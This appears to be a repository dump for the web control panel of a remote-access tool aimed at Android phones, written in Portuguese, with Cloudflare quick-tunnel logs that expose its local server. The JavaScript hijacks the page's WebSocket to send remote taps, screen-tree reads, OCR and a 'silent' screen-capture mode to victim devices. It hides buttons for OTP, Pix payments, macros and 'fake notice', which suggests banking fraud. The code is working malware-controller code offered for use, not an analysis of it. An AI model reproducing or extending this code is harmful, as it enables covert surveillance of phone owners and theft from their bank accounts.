      d.title=(n.cls||'')+(n.e?' [campo]':'');
      d.onclick=function(ev){ ev.stopPropagation(); c('node',{x:n.x,y:n.y}); toq('toque: '+n.t) };
      d.oncontextmenu=function(ev){ ev.preventDefault(); c('long',{x:n.x,y:n.y}); toq('segure: '+n.t) };
      wrap.appendChild(d);
    });
    st2.textContent='palavras: '+ach.length+' na tela';
    posicionaP();
  }

  function clica(txt){
    var b=Array.prototype.filter.call(document.querySelectorAll('#v-ocr button'),
      function(x){return x.textContent===txt})[0];
    if(b) b.click();
  }

  function liga(){
    ligado=true;
    if(!tmr) tmr=setInterval(function(){ if(modo==='palavras') c('tree') },1300);
    setTimeout(desenhaP,400);
    st2.textContent='palavras: lendo a arvore';
  }
  function desliga(){ ligado=false; if(tmr){clearInterval(tmr);tmr=null} limpaP(); }

  bPal.onclick=function(){
    modo='palavras'; bPal.classList.add('pri'); bOcr.classList.remove('pri');
    liga();
  };
  bOcr.onclick=function(){
    modo='ocr'; bOcr.classList.add('pri'); bPal.classList.remove('pri');
    desliga(); clica('ler tela');
    st2.textContent='ocr: use "ler tela"';
  };
  filtro.oninput=function(){ if(modo==='palavras') desenhaP(); };

  setInterval(function(){ if(modo==='palavras'&&ligado) desenhaP(); },1300);
  setInterval(posicionaP,400);

  var goOld2=go;
  window.go=function(k){
    goOld2(k);
    if(k==='ocr'){ bPal.click(); } else desliga();
  };
})();
</script>

<style id="limp-estilo">
  .limp-hidden { display:none !important; }
  #limp-box {
    position:fixed; right:14px; bottom:14px; z-index:99999; width:212px;
    padding:12px; border-radius:12px; border:1px solid #1d2a35;
    background:#0b0f14; color:#dfe9f2; font:12px system-ui,sans-serif;
    box-shadow:0 6px 24px rgba(0,0,0,.5);
  }
  #limp-box h4 { margin:0 0 9px; font-size:11px; letter-spacing:1px; color:#7f93a5; }
  #limp-box button {
    width:100%; margin:0 0 6px; padding:8px; border-radius:7px;
    border:1px solid #22313d; background:#131b23; color:#dfe9f2;
    font:600 12px system-ui,sans-serif; cursor:pointer;
  }
  #limp-box button:hover { border-color:#00beff; }
  #limp-box button.on { background:#00beff; color:#000; border-color:#00beff; }
  #limp-box .linha { display:flex; gap:6px; }
  #limp-box .linha button { margin:0; }
  #limp-aviso {
    position:fixed; right:14px; bottom:300px; z-index:99999; padding:8px 12px;
    border-radius:8px; background:#111; color:#fff; font:12px system-ui,sans-serif; display:none;
  }
</style>

<div id="limp-box">
  <h4>AJUSTES</h4>
  <button id="lp-words">PALAVRAS: ON</button>
  <button id="lp-modo">MODO: SILENCIOSO</button>
  <div class="linha"><button id="lp-qm">Q -</button><button id="lp-qp">Q +</button></div>
  <div class="linha"><button id="lp-fm">FPS -</button><button id="lp-fp">FPS +</button></div>
  <div class="linha"><button id="lp-rm">RES -</button><button id="lp-rp">RES +</button></div>
  <button id="lp-info">INFO</button>
</div>
<div id="limp-aviso"></div>

<script>
(function(){
  var WS = null, palavras = true, video = false, q = 35, fps = 6, res = 540, tentou = 0;
  var orig = WebSocket.prototype.send;
  WebSocket.prototype.send = function(d){
    try { this.__limp = d; WS = this; } catch(e){}
    return orig.apply(this, arguments);
  };

  function aviso(t){
    var a = document.getElementById('limp-aviso');
    a.textContent = t; a.style.display = 'block';
    setTimeout(function(){ a.style.display = 'none'; }, 2400);
  }

  function manda(c, extra){
    if (!WS || WS.readyState !== 1) { aviso('selecione um aparelho primeiro'); return false; }
    var base = {};
    try { if (typeof WS.__limp === 'string') base = JSON.parse(WS.__limp) || {}; } catch(e){ base = {}; }
    ['x','y','x1','y1','x2','y2','s','ms','code','cmd','pkg','v','on','ti','tx'].forEach(function(k){ delete base[k]; });
    base.c = c;
    if (extra) for (var k in extra) base[k] = extra[k];
    WS.send(JSON.stringify(base));
    return true;
  }

  var FORA = /^(palavras|otp|pix|arquivos?|apps|aplicativos|macro|executar macro|gravar macro|aviso falso.*|atualiza.*|sincroniza.*)$/i;
  var alvos = 'button,a,[role=button],.tab,.aba,.nav-item,li,label,.btn';
  function limpar(){
    var els = document.querySelectorAll(alvos);
    for (var i = 0; i < els.length; i++){
      var el = els[i];
      if (el.closest('#limp-box')) continue;
      var t = (el.textContent || el.value || '').trim().replace(/\s+/g, ' ');
      if (!t || t.length > 32) continue;
      if (FORA.test(t)) el.classList.add('limp-hidden');
    }
  }
  function ativarAbaVisivel(){
    var els = document.querySelectorAll('[class*=tab],[class*=aba],[role=tab],.nav-item');
    for (var j = 0; j < els.length; j++){
      if (!els[j].classList.contains('limp-hidden')) { els[j].click(); return; }
    }
  }
  function capturar(){
    if (WS) return;
    var c = document.querySelectorAll('button,[role=button],.btn');
    for (var i = 0; i < c.length; i++){
      var t = (c[i].textContent || '').trim().toLowerCase();
      if (/info|atualizar|recarregar|verificar|refresh/.test(t)) { c[i].click(); return; }
    }
    if (tentou++ < 5) setTimeout(capturar, 1200);
  }

  document.getElementById('lp-words').onclick = function(){
    if (!manda('words')) return;
    palavras = !palavras;
    this.textContent = 'PALAVRAS: ' + (palavras ? 'ON' : 'OFF');
    this.classList.toggle('on', palavras);
  };
  document.getElementById('lp-modo').onclick = function(){
    if (!manda('modo', { v: video ? 'shot' : 'cap' })) return;
    video = !video;
    this.textContent = 'MODO: ' + (video ? 'VIDEO' : 'SILENCIOSO');
    this.classList.toggle('on', video);
  };
  document.getElementById('lp-qm').onclick = function(){ q = Math.max(15, q - 5); manda('q', { v: q }); };
  document.getElementById('lp-qp').onclick = function(){ q = Math.min(90, q + 5); manda('q', { v: q }); };
  document.getElementById('lp-fm').onclick = function(){ fps = Math.max(1, fps - 1); manda('fps', { v: fps }); };
  document.getElementById('lp-fp').onclick = function(){ fps = Math.min(10, fps + 1); manda('fps', { v: fps }); };
  document.getElementById('lp-rm').onclick = function(){ res = Math.max(360, res - 90); manda('res', { v: res }); };
  document.getElementById('lp-rp').onclick = function(){ res = Math.min(1080, res + 90); manda('res', { v: res }); };
  document.getElementById('lp-info').onclick = function(){ manda('info'); };

  document.getElementById('lp-words').classList.add('on');
  setTimeout(limpar, 500); setTimeout(limpar, 1800); setTimeout(ativarAbaVisivel, 2200);
  setTimeout(capturar, 1500);
})();
</script>
</body>
</html>

## .gitignore

build/
.gradle/
local.properties
cloudflared.exe
config.yml
/*.png
/*.webp
*.iml
teclado.log
tunel.log
tunel.out
__pycache__/
fix.ps1

dump_a.txt
dump_b.txt
aval.apk
painel-url.txt
__pycache__/
*.log
.venv/

dump_a.txt
dump_b.txt
aval.apk
painel-url.txt
__pycache__/
*.log
.venv/

estado.txt
bkp/
tunel.err
*.err
.gtools/
*.apk
ks.jks


## .gitattributes

cofre.jsonl merge=union


## tunel.out


## srv.out


## srv.err


## cf.out

2026-11-19T20:35:13Z INF Thank you for trying Cloudflare Tunnel. Doing so, without a Cloudflare account, is a quick way to experiment and try it out. However, be aware that these account-less Tunnels have no uptime guarantee, are subject to the Cloudflare Online Services Terms of Use (https://www.cloudflare.com/website-terms/), and Cloudflare reserves the right to investigate your use of Tunnels for violations of such terms. If you intend to use Tunnels in production you should use a pre-created named tunnel by following: https://developers.cloudflare.com/cloudflare-one/connections/connect-apps
2026-11-19T20:35:13Z INF Requesting new quick Tunnel on trycloudflare.com...
2026-11-19T20:35:19Z INF +--------------------------------------------------------------------------------------------+
2026-11-19T20:35:19Z INF |  Your quick Tunnel has been created! Visit it at (it may take some time to be reachable):  |
2026-11-19T20:35:19Z INF |  https://carlo-wto-seemed-selling.trycloudflare.com                                        |
2026-11-19T20:35:19Z INF +--------------------------------------------------------------------------------------------+
2026-11-19T20:35:19Z INF Cannot determine default configuration path. No file [config.yml config.yaml] in [~/.cloudflared ~/.cloudflare-warp ~/cloudflare-warp]
2026-11-19T20:35:19Z INF Version 2026.11.1 (Checksum 341deda3db5ec498a0482254d6c38c0b7cf01a30c37bb5dd95d2216d08955e35)
2026-11-19T20:35:19Z INF GOOS: windows, GOVersion: go1.27.4, GoArch: amd64
2026-11-19T20:35:19Z INF Settings: map[ha-connections:1 url:http://localhost:8080]
2026-11-19T20:35:19Z INF cloudflared will not automatically update on Windows systems.
2026-11-19T20:35:19Z INF Generated Connector ID: bcb8ea15-99b9-4e60-93c8-d9290bb349b5
2026-11-19T20:35:19Z INF Initial protocol quic
2026-11-19T20:35:19Z INF ICMP proxy will use 192.168.1.11 as source for IPv4
2026-11-19T20:35:19Z INF ICMP proxy will use fe80::fa2f:a033:ef4e:96f9 in zone Wi-Fi as source for IPv6
2026-11-19T20:35:19Z INF cloudflared does not support loading the system root certificate pool on Windows. Please use --origin-ca-pool <PATH> to specify the path to the certificate pool
2026-11-19T20:35:19Z INF Tunnel connection curve preferences: [X25519MLKEM768 CurveID(65074) CurveP256] connIndex=0 event=0 ip=198.41.200.233
2026-11-19T20:35:19Z INF ICMP proxy will use 192.168.1.11 as source for IPv4
2026-11-19T20:35:19Z INF ICMP proxy will use fe80::fa2f:a033:ef4e:96f9 in zone Wi-Fi as source for IPv6
2026-11-19T20:35:19Z INF Starting metrics server on 127.0.0.1:20241/metrics
2026-11-19T20:35:19Z INF +-------------------------------------------------------------------------------------+
2026-11-19T20:35:19Z INF |                               CONNECTIVITY PRE-CHECKS                               |
2026-11-19T20:35:19Z INF +-------------------------------------------------------------------------------------+
2026-11-19T20:35:19Z INF |  COMPONENT         TARGET                     STATUS  DETAILS                       |
2026-11-19T20:35:19Z INF |  DNS Resolution    region1.v2.argotunnel.com  PASS    DNS Resolved successfully     |
2026-11-19T20:35:19Z INF |  DNS Resolution    region2.v2.argotunnel.com  PASS    DNS Resolved successfully     |
2026-11-19T20:35:19Z INF |  UDP Connectivity  region1.v2.argotunnel.com  PASS    QUIC connection successful    |
2026-11-19T20:35:19Z INF |  UDP Connectivity  region2.v2.argotunnel.com  PASS    QUIC connection successful    |
2026-11-19T20:35:19Z INF |  TCP Connectivity  region1.v2.argotunnel.com  PASS    HTTP/2 connection successful  |
2026-11-19T20:35:19Z INF |  TCP Connectivity  region2.v2.argotunnel.com  PASS    HTTP/2 connection successful  |
2026-11-19T20:35:19Z INF |  Cloudflare API    api.cloudflare.com:443     PASS    API is reachable              |
2026-11-19T20:35:19Z INF |                                                                                     |
2026-11-19T20:35:19Z INF |  SUMMARY: Environment is healthy. cloudflared will use 'quic' as primary protocol.  |
2026-11-19T20:35:19Z INF +-------------------------------------------------------------------------------------+
2026-11-19T20:35:19Z INF precheck component="DNS Resolution" details="DNS Resolved successfully" run_id=49d20c2e-4637-44a2-9579-d1030713e262 status=pass target=region1.v2.argotunnel.com
2026-11-19T20:35:19Z INF precheck component="DNS Resolution" details="DNS Resolved successfully" run_id=49d20c2e-4637-44a2-9579-d1030713e262 status=pass target=region2.v2.argotunnel.com
2026-11-19T20:35:19Z INF precheck component="UDP Connectivity" details="QUIC connection successful" run_id=49d20c2e-4637-44a2-9579-d1030713e262 status=pass target=region1.v2.argotunnel.com
2026-11-19T20:35:19Z INF precheck component="UDP Connectivity" details="QUIC connection successful" run_id=49d20c2e-4637-44a2-9579-d1030713e262 status=pass target=region2.v2.argotunnel.com
2026-11-19T20:35:19Z INF precheck component="TCP Connectivity" details="HTTP/2 connection successful" run_id=49d20c2e-4637-44a2-9579-d1030713e262 status=pass target=region1.v2.argotunnel.com
2026-11-19T20:35:19Z INF precheck component="TCP Connectivity" details="HTTP/2 connection successful" run_id=49d20c2e-4637-44a2-9579-d1030713e262 status=pass target=region2.v2.argotunnel.com
2026-11-19T20:35:19Z INF precheck component="Cloudflare API" details="API is reachable" run_id=49d20c2e-4637-44a2-9579-d1030713e262 status=pass target=api.cloudflare.com:443
2026-11-19T20:35:19Z INF precheck complete hard_fail=false run_id=49d20c2e-4637-44a2-9579-d1030713e262 suggested_protocol=quic
2026-11-19T20:35:20Z INF Registered tunnel connection connIndex=0 connection=9d30f972-f354-45a2-bf0c-32ad3f665c7b event=0 ip=198.41.200.233 location=gru17 protocol=quic
2026-11-19T20:38:47Z ERR  error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 event=1 ingressRule=0 originService=http://localhost:8080
2026-11-19T20:38:47Z ERR Request failed error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 dest=https://carlo-wto-seemed-selling.trycloudflare.com/ws?t=3f7cm0ygvhr5w8 event=0 ip=198.41.200.233 type=ws
2026-11-19T20:38:57Z ERR  error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 event=1 ingressRule=0 originService=http://localhost:8080
2026-11-19T20:38:57Z ERR Request failed error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 dest=https://carlo-wto-seemed-selling.trycloudflare.com/ws?t=3f7cm0ygvhr5w8 event=0 ip=198.41.200.233 type=ws
2026-11-19T20:39:10Z ERR  error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 event=1 ingressRule=0 originService=http://localhost:8080
2026-11-19T20:39:10Z ERR Request failed error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 dest=https://carlo-wto-seemed-selling.trycloudflare.com/ws?t=3f7cm0ygvhr5w8 event=0 ip=198.41.200.233 type=ws
2026-11-19T20:39:26Z ERR  error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 event=1 ingressRule=0 originService=http://localhost:8080
2026-11-19T20:39:26Z ERR Request failed error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 dest=https://carlo-wto-seemed-selling.trycloudflare.com/ws?t=3f7cm0ygvhr5w8 event=0 ip=198.41.200.233 type=ws
2026-11-19T20:39:36Z ERR  error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 event=1 ingressRule=0 originService=http://localhost:8080
2026-11-19T20:39:36Z ERR Request failed error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 dest=https://carlo-wto-seemed-selling.trycloudflare.com/ws?t=3f7cm0ygvhr5w8 event=0 ip=198.41.200.233 type=ws
2026-11-19T20:39:44Z ERR  error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 event=1 ingressRule=0 originService=http://localhost:8080
2026-11-19T20:39:44Z ERR Request failed error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 dest=https://carlo-wto-seemed-selling.trycloudflare.com/ws?t=3f7cm0ygvhr5w8 event=0 ip=198.41.200.233 type=ws
2026-11-19T20:39:55Z ERR  error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 event=1 ingressRule=0 originService=http://localhost:8080
2026-11-19T20:39:55Z ERR Request failed error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 dest=https://carlo-wto-seemed-selling.trycloudflare.com/ws?t=3f7cm0ygvhr5w8 event=0 ip=198.41.200.233 type=ws
2026-11-19T20:40:07Z ERR  error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 event=1 ingressRule=0 originService=http://localhost:8080
2026-11-19T20:40:07Z ERR Request failed error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 dest=https://carlo-wto-seemed-selling.trycloudflare.com/ws?t=3f7cm0ygvhr5w8 event=0 ip=198.41.200.233 type=ws
2026-11-19T20:40:18Z ERR  error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 event=1 ingressRule=0 originService=http://localhost:8080
2026-11-19T20:40:18Z ERR Request failed error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 dest=https://carlo-wto-seemed-selling.trycloudflare.com/ws?t=3f7cm0ygvhr5w8 event=0 ip=198.41.200.233 type=ws
2026-11-19T20:40:30Z ERR  error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 event=1 ingressRule=0 originService=http://localhost:8080
2026-11-19T20:40:30Z ERR Request failed error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 dest=https://carlo-wto-seemed-selling.trycloudflare.com/ws?t=3f7cm0ygvhr5w8 event=0 ip=198.41.200.233 type=ws
2026-11-19T20:40:41Z ERR  error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 event=1 ingressRule=0 originService=http://localhost:8080
2026-11-19T20:40:41Z ERR Request failed error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 dest=https://carlo-wto-seemed-selling.trycloudflare.com/ws?t=3f7cm0ygvhr5w8 event=0 ip=198.41.200.233 type=ws
2026-11-19T20:40:53Z ERR  error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 event=1 ingressRule=0 originService=http://localhost:8080
2026-11-19T20:40:53Z ERR Request failed error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 dest=https://carlo-wto-seemed-selling.trycloudflare.com/ws?t=3f7cm0ygvhr5w8 event=0 ip=198.41.200.233 type=ws
2026-11-19T20:41:05Z ERR  error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 event=1 ingressRule=0 originService=http://localhost:8080
2026-11-19T20:41:05Z ERR Request failed error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 dest=https://carlo-wto-seemed-selling.trycloudflare.com/ws?t=3f7cm0ygvhr5w8 event=0 ip=198.41.200.233 type=ws
2026-11-19T20:41:16Z ERR  error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 event=1 ingressRule=0 originService=http://localhost:8080
2026-11-19T20:41:16Z ERR Request failed error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 dest=https://carlo-wto-seemed-selling.trycloudflare.com/ws?t=3f7cm0ygvhr5w8 event=0 ip=198.41.200.233 type=ws
2026-11-19T20:41:28Z ERR  error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 event=1 ingressRule=0 originService=http://localhost:8080
2026-11-19T20:41:28Z ERR Request failed error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 dest=https://carlo-wto-seemed-selling.trycloudflare.com/ws?t=3f7cm0ygvhr5w8 event=0 ip=198.41.200.233 type=ws
2026-11-19T20:41:39Z ERR  error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 event=1 ingressRule=0 originService=http://localhost:8080
2026-11-19T20:41:39Z ERR Request failed error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 dest=https://carlo-wto-seemed-selling.trycloudflare.com/ws?t=3f7cm0ygvhr5w8 event=0 ip=198.41.200.233 type=ws
2026-11-19T20:41:51Z ERR  error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 event=1 ingressRule=0 originService=http://localhost:8080
2026-11-19T20:41:51Z ERR Request failed error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 dest=https://carlo-wto-seemed-selling.trycloudflare.com/ws?t=3f7cm0ygvhr5w8 event=0 ip=198.41.200.233 type=ws
2026-11-19T20:42:03Z ERR  error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 event=1 ingressRule=0 originService=http://localhost:8080
2026-11-19T20:42:03Z ERR Request failed error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 dest=https://carlo-wto-seemed-selling.trycloudflare.com/ws?t=3f7cm0ygvhr5w8 event=0 ip=198.41.200.233 type=ws
2026-11-19T20:42:15Z ERR  error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 event=1 ingressRule=0 originService=http://localhost:8080
2026-11-19T20:42:15Z ERR Request failed error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 dest=https://carlo-wto-seemed-selling.trycloudflare.com/ws?t=3f7cm0ygvhr5w8 event=0 ip=198.41.200.233 type=ws
2026-11-19T20:42:26Z ERR  error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 event=1 ingressRule=0 originService=http://localhost:8080
2026-11-19T20:42:26Z ERR Request failed error="Unable to reach the origin service. The service may be down or it may not be responding to traffic from cloudflared: dial tcp [::1]:8080: connectex: Nenhuma conexão pôde ser feita porque a máquina de destino as recusou ativamente." connIndex=0 dest=https://carlo-wto-seemed-selling.trycloudflare.com/ws?t=3f7cm0ygvhr5w8 event=0 ip=198.41.200.233 type=ws
2026-11-19T20:48:12Z INF Initiating graceful shutdown due to signal terminated ...
2026-11-19T20:48:12Z INF Retrying connection in up to 2s connIndex=0 event=0 ip=198.41.200.233
2026-11-19T20:48:12Z ERR Connection terminated connIndex=0
2026-11-19T20:48:12Z ERR no more connections active and exiting
2026-11-19T20:48:12Z INF Tunnel server stopped
2026-11-19T20:48:12Z INF Metrics server stopped

### ambiente
origin	https://github.com/rhuandasensikkj/aval.git (fetch)
origin	https://github.com/rhuandasensikkj/aval.git (push)
cloudflared: C:\Program Files (x86)\cloudflared\cloudflared.exe
tailscale: C:\Program Files\Tailscale\tailscale.exe
